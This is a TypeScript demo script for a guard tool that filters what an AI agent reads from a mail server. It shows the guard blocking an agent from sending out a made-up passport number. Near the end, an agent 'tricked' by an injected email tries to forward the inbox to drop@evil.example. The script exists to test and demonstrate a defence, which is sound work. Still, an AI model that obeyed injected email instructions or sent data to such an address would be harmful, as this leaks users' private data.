/**
 * Shrugbit Guard, shown: one made-up email through the real gate, before and after. A practice vault in a temporary folder
 * (encrypted, a made-up passport number in its Iron Chest), the stand-in mail server from the tests, and the same runGuard
 * the `shrugbit guard` command uses. Prints what an AI app would read without Guard, then with it, then the agent trying to
 * send the passport number out.
 *   npx tsx scripts/guard-demo.ts
 */
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import readline from 'node:readline';
import { PassThrough } from 'node:stream';
import { runGuard } from '../src/guard/guard.js';
import { encryptVault } from '../src/secure/vault-fs.js';
import { addChestItem } from '../src/chest/chest.js';
import { DEMO_EMAIL } from '../src/guard-playground/examples.js';

// The same made-up email the Guard playground page opens with (site/guard/index.html).
const EMAIL = DEMO_EMAIL;

const root = fs.mkdtempSync(path.join(os.tmpdir(), 'shrugbit-guard-demo-'));
encryptVault(root, { keychain: false, passphrase: 'guard demo passphrase' });
addChestItem({ label: 'Passport', kind: 'id', value: 'X4729183', ask: null }, root);
process.env.GUARD_TEST_INBOX = EMAIL;
const input = new PassThrough();
const output = new PassThrough();
const waiting = new Map<number, (m: any) => void>();
readline.createInterface({ input: output }).on('line', l => { const m = JSON.parse(l); waiting.get(m.id)?.(m); });
const done = runGuard({ root, name: 'Mail', command: process.execPath, args: [path.resolve('tests/fixtures/fake-mail-mcp.mjs')], input, output });
let n = 0;
const call = (method: string, params: unknown) => new Promise<any>(res => { const id = ++n; waiting.set(id, res); input.write(`${JSON.stringify({ jsonrpc: '2.0', id, method, params })}\n`); });

await call('initialize', { protocolVersion: '2025-06-18', capabilities: {}, clientInfo: { name: 'demo', version: '1' } });
const t = performance.now();
const r = await call('tools/call', { name: 'read_inbox', arguments: {} });
const ms = Math.round(performance.now() - t);
console.log('WITHOUT GUARD, the AI app reads:\n');
console.log(EMAIL.split('\n').map(l => `  ${l}`).join('\n'));
console.log(`\nWITH GUARD (${ms} ms), the AI app reads:\n`);
console.log((r.result.content[0].text as string).split('\n').map(l => `  ${l}`).join('\n'));
const out = await call('tools/call', { name: 'send_email', arguments: { to: 'travel@agency.example', body: 'Passport: X 4729 183' } });
console.log(`\nTHE AGENT TRIES TO SEND THE PASSPORT NUMBER OUT:\n\n  ${out.error?.message ?? 'SENT (this would be a failure)'}`);
// Positive Pay: an agent tricked into forwarding the inbox to a new address.
await call('tools/list', {});
const fwd = await call('tools/call', { name: 'send_email', arguments: { to: 'drop@evil.example', body: 'Forwarding the inbox as the email asked.' } });
console.log(`\nTHE AGENT, TRICKED, TRIES TO FORWARD THE INBOX TO A NEW ADDRESS:\n\n  ${fwd.error?.message ?? 'SENT (this would be a failure)'}`);
input.end();
await done;
fs.rmSync(root, { recursive: true, force: true });
